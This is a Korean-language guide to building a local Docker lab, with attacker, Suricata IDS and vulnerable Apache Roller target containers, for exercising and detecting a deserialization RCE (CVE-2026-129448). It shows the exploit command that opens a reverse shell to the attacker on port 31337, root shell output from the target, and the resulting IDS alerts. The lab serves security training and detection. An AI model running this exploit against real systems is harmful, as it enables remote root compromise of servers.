# Window OS에서 IAI 환경 구성
## ▶️ VulnCheck Docker hub
- https://hub.docker.com/u/vulncheck
- Docker compose를 실행하면 Image를 위 Docker hub에서 다운로드 함
- (예) image: vulncheck/roller:vcai.6.1.5.1f8c26.591f4a671963.v 라고 yml 파일에 명시되어 있을 경우, docker pull vulncheck/roller:vcai......이 자동 실행되어 Image를 다운로드 함
  
### 1. WSL (Window Subsystem for Linux) 설치
- Powershell 관리자 권한 실행
- wsl --install
- 시스템 재시작
- 설치 자동 진행 & 완료
  
### 2. Docker Desktop 설치
- Download : https://www.docker.com/products/docker-desktop
- WSL 환경에서 다운로드 한 파일 설치

### 3. Powershell에서 Docker compose 설치 상태 확인
- docker composer version </br>
  Docker Compose version v5.8.1
- Docker 실행 후 WSL Integration 활성화 </br>
<img width="500" height="300" alt="image" src="https://github.com/user-attachments/assets/45720e7e-f198-47de-9719-f8f41ae6c1d7" />


### 4. WSL prompt 상에서 스크립트(start.sh) 실행하여 Container 배포
- ./start.sh </br>
  <img width="600" height="140" alt="image" src="https://github.com/user-attachments/assets/c84ab1de-0fe0-4311-b6b0-72f2c705bc47" /> </br>
- 준비 완료 </br>
  <img width="600" height="312" alt="image" src="https://github.com/user-attachments/assets/49de7525-6463-4a74-af3e-423e03b9c381" />
- 상태 확인 </br>
~~~
sdkim@DESKTOP-V80O7PI:/mnt/d/iai-config-cve-2026-129448/iai-lab-cve-2026-129448$ docker compose ps
NAME                                 IMAGE                                               COMMAND                  SERVICE    CREATED       STATUS                 PORTS
iai-lab-cve-2026-129448-attacker-1   iai-attacker:base                                   "/bin/sh -c 'cp /vul…"   attacker   6 hours ago   Up 6 hours
iai-lab-cve-2026-129448-ids-1        jasonish/suricata:8.0.4                             "suricata -c /etc/su…"   ids        6 hours ago   Up 6 hours
iai-lab-cve-2026-129448-target-1     vulncheck/roller:vcai.6.1.5.1f8c26.591f4a671963.v   "catalina.sh run"        target     6 hours ago   Up 6 hours (healthy)   127.0.0.1:8080->8080/tcp
~~~

### 5. 실습 실행
#### (1) Target 확인
- WSL 터미널 창을 하나 더 Open 후 웹서버 실행상태 확인
  ~~~
  curl http://127.0.0.1:8080/
  ~~~
#### (2) IDS 로그 띄우기
- WSL 터미널 창을 하나 더 Open 후 iai-lab-cve-xxxx 폴더로 이동
  ~~~
  tail -f suricata-logs/fast.log
  ~~~
- 공격실행 시 log 발생
#### (3) 공격자 컴퓨터에서 익스플로잇 실행
- 공격자 Container로 이동
  ~~~
  docker compose exec attacker sh
  ~~~
- 취약 상태인지 확인
  ~~~
  sdkim@DESKTOP-V80O7PI:/mnt/d/iai-config-cve-2026-129448/iai-lab-cve-2026-129448$ docker compose exec attacker sh
  #
  #./exploit -rhost target -rport 8080 -v
  time=2026-12-01T06:36:22.470Z level=STATUS msg="Starting target" index=0 host=target port=8080 ssl=false "ssl auto"=false
  time=2026-12-01T06:36:22.473Z level=STATUS msg="Validating Apache Roller target" host=target port=8080
  time=2026-12-01T06:36:22.875Z level=SUCCESS msg="Target verification succeeded!" host=target port=8080 verified=true
  ~~~
- 공격 시도
  ~~~
  # ./exploit -rhost target -rport 8080 -lhost attacker -lport 31337 -e
  time=2026-12-01T06:39:13.795Z level=STATUS msg="Starting listener on attacker:31337"
  time=2026-12-01T06:39:13.816Z level=STATUS msg="Starting target" index=0 host=target port=8080 ssl=false "ssl auto"=false
  time=2026-12-01T06:39:13.816Z level=STATUS msg="Sending the serialized gadget to http://target:8080/roller-services/xmlrpc"
  time=2026-12-01T06:39:13.949Z level=SUCCESS msg="Caught new shell from 172.18.0.3:54380"
  time=2026-12-01T06:39:13.949Z level=STATUS msg="Active shell from 172.18.0.3:54380"
  > time=2026-12-01T06:39:14.817Z level=SUCCESS msg="Exploit successfully completed" exploited=true ## remote shell 획득
  > time=2026-12-01T06:39:23.817Z level=ERROR msg="HTTP request error: Post \"http://target:8080/roller-services/xmlrpc\": context deadline exceeded (Client.Timeout exceeded while awaiting headers)"
  > id  ## id 입력
  uid=0(root) gid=0(root) groups=0(root)
  > uname -a  ## 공격대상 정보 확인
  Linux target 6.18.58.1-microsoft-standard-WSL2 #1 SMP PREEMPT_DYNAMIC Tue Oct 27 00:24:11 UTC 2026 x86_64 GNU/Linux
  ~~~
- 공격 탐지 (Suricata)
~~~
sdkim@DESKTOP-V80O7PI:/mnt/d/iai-config-cve-2026-129448/iai-lab-cve-2026-129448$ docker compose exec ids sh
sh-5.1#
sh-5.1# cd /var/log/suricata/
sh-5.1# ls
eve.json  fast.log
sh-5.1# cat fast.log
12/01/2026-06:39:23.817389  [*] [1:12702965:1] VULNCHECK CVE-2026-129448 Apache Roller XML-RPC Java Deserialization RCE Attempt [*] [Classification: Web Application Attack] [Priority: 1] {TCP} 172.18.0.2:52380 -> 172.18.0.3:8080
12/01/2026-06:46:52.810607  [*] [1:12702965:1] VULNCHECK CVE-2026-129448 Apache Roller XML-RPC Java Deserialization RCE Attempt [*] [Classification: Web Application Attack] [Priority: 1] {TCP} 172.18.0.2:52190 -> 172.18.0.3:8080
~~~
